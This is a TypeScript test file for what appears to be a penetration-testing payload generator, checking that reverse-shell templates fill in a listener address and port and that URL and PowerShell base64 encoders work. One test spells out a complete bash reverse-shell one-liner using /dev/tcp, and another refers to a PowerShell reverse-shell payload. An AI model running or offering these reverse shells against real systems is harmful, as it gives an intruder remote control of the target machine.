import { describe, it, expect } from "vitest";
import { PAYLOADS } from "./payloads";
import { render, encode, Context } from "../../lib/template";

const ctx: Context = { inputs: { lhost: "10.10.14.7", lport: "9001" }, roles: {}, vars: {}, settings: {} }

describe("payloads", () => {
  it("every payload has unique id and renders cleanly", () => {
    const ids = new Set<string>()
    for (const p of PAYLOADS) {
      expect(ids.has(p.id)).toBe(false)
      ids.add(p.id)
      const r = render(p.template, ctx)
      expect(r.missing).toEqual([])
    }
  })

  it("fills lhost and lport", () => {
    const bash = PAYLOADS.find((p) => p.id === "rev-bash-i")!
    expect(render(bash.template, ctx).text).toBe("bash -i >& /dev/tcp/10.10.14.7/9001 0>&1")
  })

  it("powershell base64 round-trips as utf16le", () => {
    const psh = PAYLOADS.find((p) => p.id === "rev-powershell")!
    const raw = render(psh.template, ctx).text
    const enc = encode(raw, "pwsh_b64")
    expect(Buffer.from(enc, "base64").toString("utf16le")).toBe(raw)
  })

  it("url encoding escapes spaces", () => {
    expect(encode("a b", "url")).toBe("a%20b")
    expect(encode("a b", "doubleurl")).toBe("a%2520b")
  })
})
